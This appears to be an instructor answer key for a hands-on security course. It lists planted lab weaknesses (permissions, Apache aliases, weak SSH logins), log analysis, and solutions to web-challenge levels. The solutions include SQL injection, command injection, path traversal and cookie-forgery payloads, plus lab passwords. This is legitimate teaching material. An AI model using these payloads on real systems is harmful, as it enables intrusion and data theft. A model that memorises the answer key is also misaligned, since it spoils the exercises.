# Instructor answer key — do not give to students before they try

## Baseline weaknesses (Days 01–15)
| ID | Weakness | Where | Proof | Fix (Day) |
|---|---|---|---|---|
| W1 | `/srv/skills/private` 755 + report.txt 644 → any local user reads the report | filesystem | `sudo -u outsider test -r …; echo $?` → 0 | dir 750, file 640 (09) |
| W2 | `Alias /files` → same folder, `Require all granted` + `Indexes`: anonymous HTTP read | skills.conf | `curl …/files/report.txt` → 200 | remove alias (10) |
| W3 | `/secure` uses `Require valid-user` → outsider (has htpasswd entry) reads, comment says webusers only | skills.conf | `curl -u outsider:outsider …/secure/salaries.csv` → 200 | `Require group webusers` (10) |
| W4 | `.htpasswd` inside DocumentRoot, and a `<Files ".htpasswd">` block overrides Apache's default 403 for `.ht*` → hashes downloadable | skills.conf | `curl …/.htpasswd` → 200 | move to /etc/apache2, delete the `<Files>` block (10) |
| W5 | `Options Indexes` on public root | skills.conf | — (index.html hides it) | `-Indexes` (10) |
| W6 | panel on 0.0.0.0:9090 serves `config.ini` with db password | panel.service | `curl :9090/config.ini` | ufw: 9090 only from 10.54.0.20, service keeps running (13) |
| W7 | SSH: PermitRootLogin yes, PasswordAuthentication yes, root:toor, weak member/anna passwords | sshd_config.d/50-skills.conf | `sshd -T` | key only, AllowUsers (12) |
| W8 | no firewall | ufw inactive | `ufw status` | (13) |
| W9 | ServerTokens Full leaks versions | security.conf | `curl -I` | Prod/Off (10 bonus) |

Two **independent** causes of the report leak: W1 (local filesystem) and W2 (HTTP alias). W3 is a third, separate path (authenticated non-member).

## Day 07 log story
10:00:05–09 203.0.113.66 (gobuster) lists `/files/`, downloads report.txt, salaries.csv and `/.htpasswd` (all 200) → W2 + W4.
10:00:20–44 25×401 on `/secure/` (hydra brute force), 10:00:50 200 as **anna** → weak password, offline-crackable from the leaked .htpasswd too.
09:10:10 internal 10.54.0.21 as **outsider** read `/secure/salaries.csv` (200) → W3.

## Day 08 mock (HR)
- Cause A (filesystem): `/srv/hr` 755, `payroll` 2775, csv 664 → outsider/member read it locally. `namei -l` shows `r` for others on every component.
- Cause B (Apache): `<RequireAny>` with `Require ip 10.54.0.0/24` → anyone in the LAN gets the file **without a password** (`curl …/hr/payroll-2026-12.csv` from the client → 200); `Options Indexes` lists it. Note the log line 07:41:02 from 10.54.0.20 without a user.
- Extra: outsider has an account in hr.htpasswd (irrelevant while `Require user ilze`, but should be removed). Severity A ≈ 7, B ≈ 9 (IBANs + salaries, GDPR).
- `www-data` is in the `hr` group on purpose: after fix A (dir 2750, file 640) Apache can still read the file, so cause B still leaks it.

## Day 21 additions
`/srv/finance` 777 + ledger 666 (anyone writes — integrity!), `/finance` Alias with `Require all granted`, `backup-api` 0.0.0.0:8443 serving the folder, `PermitEmptyPasswords yes`. Plus all baseline W1–W9.

## Task 3 solutions
| Level | Solution |
|---|---|
| L1 | comment → `/l1/dev-notes.txt`; `/robots.txt` → `/l1/old-backup/` |
| L2 | `-A SkillsBrowser`; `-d score=100`; `-H 'X-Forwarded-For: 192.168.1.1'` |
| L3 | cookie `role=YWRtaW4=` (base64 admin) |
| L4 | `/l4/invoice?id=1001` |
| L5 | `/l5/download?file=../secret_flag.txt` |
| L6 | `/l6/login.php.bak` → admin / Skills2027 |
| L7 | user `admin' --`; `/l7/products?id=0 union select k,v from secrets` |
| L8 | host `x; cat l8_flag.txt` |
| MOCK | robots → `/mock/staff-only/config.bak` → support / Northwind!1 → orders `id=5001` |
| FINAL | `/final/search?q=' or 1=1--` (or `' union select 1,title from tickets--`) |

Reference Task 2 solution: `instructor/solution-task2.sh` (scores 50/50 on Day 15).
